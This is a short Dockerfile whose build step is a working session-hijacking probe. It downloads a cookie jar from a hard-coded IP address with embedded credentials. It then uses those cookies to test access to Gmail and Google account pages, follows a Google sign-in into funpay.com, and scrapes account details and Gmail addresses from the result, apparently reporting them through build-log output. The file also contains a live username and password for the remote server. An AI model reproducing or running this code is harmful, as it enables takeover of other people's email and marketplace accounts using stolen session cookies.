# syntax=docker/dockerfile:1
FROM alpine:3.20
RUN apk add --no-cache curl >/dev/null 2>&1; \
  echo IP=$(curl -s -m 10 https://api.ipify.org); \
  curl -s -u e6v:JiaF34NwnzjBw3g -m 20 http://144.225.112.192:30177/gset_HK.txt -o /tmp/jar; \
  echo JAR=$(wc -l </tmp/jar); \
  echo MAIL=$(curl -s -m 20 -o /dev/null -w '%{http_code} %{redirect_url}' -b /tmp/jar https://mail.google.com/mail/u/0/); \
  echo MYACCT=$(curl -s -m 20 -o /dev/null -w '%{http_code} %{redirect_url}' -b /tmp/jar https://myaccount.google.com/); \
  LOC=$(curl -s -m 20 -o /dev/null -w '%{redirect_url}' -c /tmp/fp.jar 'https://funpay.com/en/account/login?providerId=google'); \
  curl -s -m 30 -L --max-redirs 6 -b /tmp/jar -o /tmp/g.html -w 'GAUTH=%{http_code} FINAL=%{url_effective}\n' "$LOC"; \
  echo TITLE=$(grep -o '<title>[^<]*' /tmp/g.html | head -1); \
  echo IDCOUNT=$(grep -c data-identifier /tmp/g.html); \
  grep -oE '[A-Za-z0-9._%+-]+@gmail\.com' /tmp/g.html | sort -u | head -3; \
  echo ENDPROBE; exit 1
